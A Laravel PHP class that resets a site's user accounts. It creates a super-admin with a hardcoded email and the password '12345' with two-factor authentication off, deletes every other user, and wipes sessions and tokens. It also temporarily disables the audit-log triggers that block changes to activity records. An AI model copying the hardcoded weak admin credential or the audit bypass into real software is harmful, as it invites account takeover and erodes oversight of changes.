<?php

namespace App\Support;

use App\Models\User;
use App\Models\UserLevel;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\Schema;
use Illuminate\Support\Str;

class UserAccountCleanup
{
    public const EMAIL = 'goprohome@hotmail.com';

    public const PASSWORD = '12345';

    /**
     * @return list<string>
     */
    public static function keptLevelNames(): array
    {
        return array_column(UserLevelCatalog::definitions(), 'name');
    }

    public static function run(): void
    {
        if (app()->environment('testing') || ! Schema::hasTable('users') || ! Schema::hasTable('user_levels')) {
            return;
        }

        UserLevelCatalog::seed();

        $levelId = (int) DB::table('user_levels')->where('name', UserLevel::SUPER_ADMIN)->value('id');

        if ($levelId < 1) {
            return;
        }

        $userId = self::ensureSuperAdmin($levelId);

        self::reassignRestrictedUserReferences($userId);
        self::withActivityUpdatesAllowed(function () use ($userId): void {
            DB::table('users')->where('id', '!=', $userId)->delete();
        });

        self::clearAuthTables($userId);
        self::deleteUnusedLevels();
        self::resetKeptLevelPermissions();
        self::pointUserDefaultsAtKeptLevels($levelId);

        $user = User::query()->find($userId);
        if ($user) {
            UserMemberships::ensureDefault($user);
        }
    }

    private static function ensureSuperAdmin(int $levelId): int
    {
        $existingId = DB::table('users')->where('email', self::EMAIL)->value('id');
        $payload = [
            'name' => self::EMAIL,
            'email' => self::EMAIL,
            'email_verified_at' => now(),
            'password' => Hash::make(self::PASSWORD),
            'role' => 'super_admin',
            'level_id' => $levelId,
            'is_master' => true,
            'account_status' => 'active',
            'two_factor_enabled' => false,
            'failed_login_attempts' => 0,
            'login_locked_at' => null,
            'permission_overrides' => null,
            'mobile_permission_overrides' => null,
            'deleted_at' => null,
            'updated_at' => now(),
        ];

        if ($existingId) {
            DB::table('users')->where('id', $existingId)->update($payload);

            return (int) $existingId;
        }

        return (int) DB::table('users')->insertGetId([
            ...$payload,
            'uuid' => (string) Str::uuid(),
            'created_at' => now(),
        ]);
    }

    private static function reassignRestrictedUserReferences(int $userId): void
    {
        $restricted = [
            'contact_directory_activities' => ['created_by'],
            'contact_directory_contacts' => ['owner_id'],
            'contact_directory_email_templates' => ['owner_id'],
            'contact_directory_follow_ups' => ['assigned_user_id', 'completed_by', 'created_by'],
            'contact_directory_inquiries' => ['assigned_user_id', 'created_by', 'waiting_on_user_id'],
            'contact_directory_price_request_preferred_quotes' => ['selected_by'],
            'contact_directory_price_requests' => ['owner_id'],
            'contact_directory_supplier_quotes' => ['created_by', 'reviewed_by'],
            'daily_osha_meetings' => ['foreman_id'],
            'project_status_updates' => ['user_id'],
        ];

        foreach ($restricted as $table => $columns) {
            if (! Schema::hasTable($table)) {
                continue;
            }

            foreach ($columns as $column) {
                if (! Schema::hasColumn($table, $column)) {
                    continue;
                }

                DB::table($table)->whereNotNull($column)->where($column, '!=', $userId)->update([$column => $userId]);
            }
        }

        if (Schema::hasTable('employees') && Schema::hasColumn('employees', 'user_id')) {
            DB::table('employees')->whereNotNull('user_id')->where('user_id', '!=', $userId)->update(['user_id' => null]);
        }

        if (Schema::hasTable('users') && Schema::hasColumn('users', 'employee_id')) {
            DB::table('users')->update(['employee_id' => null]);
        }
    }

    private static function withActivityUpdatesAllowed(callable $callback): void
    {
        $driver = DB::connection()->getDriverName();

        try {
            if ($driver === 'pgsql') {
                if (Schema::hasTable('user_activities')) {
                    DB::unprepared('ALTER TABLE user_activities DISABLE TRIGGER user_activities_no_update');
                }
                if (Schema::hasTable('user_activity_archives')) {
                    DB::unprepared('ALTER TABLE user_activity_archives DISABLE TRIGGER user_activity_archives_no_update');
                }
            }

            if ($driver === 'mysql') {
                DB::unprepared('DROP TRIGGER IF EXISTS user_activities_no_update');
                DB::unprepared('DROP TRIGGER IF EXISTS user_activity_archives_no_update');
            }

            $callback();
        } finally {
            if ($driver === 'pgsql') {
                if (Schema::hasTable('user_activities')) {
                    DB::unprepared('ALTER TABLE user_activities ENABLE TRIGGER user_activities_no_update');
                }
                if (Schema::hasTable('user_activity_archives')) {
                    DB::unprepared('ALTER TABLE user_activity_archives ENABLE TRIGGER user_activity_archives_no_update');
                }
            }

            if ($driver === 'mysql') {
                self::restoreMysqlUpdateTriggers();
            }
        }
    }

    private static function restoreMysqlUpdateTriggers(): void
    {
        if (Schema::hasTable('user_activities')) {
            DB::unprepared(<<<'SQL'
CREATE TRIGGER user_activities_no_update
BEFORE UPDATE ON user_activities
FOR EACH ROW
SIGNAL SQLSTATE '45000'
SET MESSAGE_TEXT = 'Activity audit records cannot be changed.'
SQL);
        }

        if (Schema::hasTable('user_activity_archives')) {
            DB::unprepared(<<<'SQL'
CREATE TRIGGER user_activity_archives_no_update
BEFORE UPDATE ON user_activity_archives
FOR EACH ROW
SIGNAL SQLSTATE '45000'
SET MESSAGE_TEXT = 'Activity audit records cannot be changed.'
SQL);
        }
    }

    private static function clearAuthTables(int $userId): void
    {
        foreach (['sessions', 'password_reset_tokens', 'personal_access_tokens', 'two_factor_challenges'] as $table) {
            if (Schema::hasTable($table)) {
                DB::table($table)->delete();
            }
        }

        if (Schema::hasTable('user_company_memberships')) {
            DB::table('user_company_memberships')->where('user_id', '!=', $userId)->delete();
        }
    }

    private static function deleteUnusedLevels(): void
    {
        $keep = self::keptLevelNames();

        DB::table('user_levels')->whereNotIn('name', $keep)->update(['parent_id' => null]);
        DB::table('user_levels')->whereNotIn('name', $keep)->delete();

        $kept = [
            'parent_id' => null,
            'updated_at' => now(),
        ];

        if (Schema::hasColumn('user_levels', 'is_active')) {
            $kept['is_active'] = true;
        }

        if (Schema::hasColumn('user_levels', 'deprecated')) {
            $kept['deprecated'] = false;
        }

        DB::table('user_levels')->whereIn('name', $keep)->update($kept);
        UserLevelCatalog::nestClientLevels();
    }

    private static function resetKeptLevelPermissions(): void
    {
        UserLevel::query()
            ->whereIn('name', self::keptLevelNames())
            ->orderBy('id')
            ->each(function (UserLevel $level): void {
                $permissions = $level->isSuperAdminLevel()
                    ? $level->builtInPermissions()
                    : $level->defaultPermissions();

                $level->forceFill([
                    'permissions' => $permissions,
                    'mobile_permissions' => $permissions,
                    'scope' => $level->resolvedScope(),
                ])->save();
            });
    }

    private static function pointUserDefaultsAtKeptLevels(int $superAdminLevelId): void
    {
        if (! Schema::hasTable('app_settings')) {
            return;
        }

        $employeeId = DB::table('user_levels')->where('name', UserLevel::EMPLOYEE)->value('id') ?: $superAdminLevelId;

        DB::table('app_settings')
            ->where('key', 'user_defaults.level_id')
            ->update(['value' => (string) $employeeId]);
    }
}
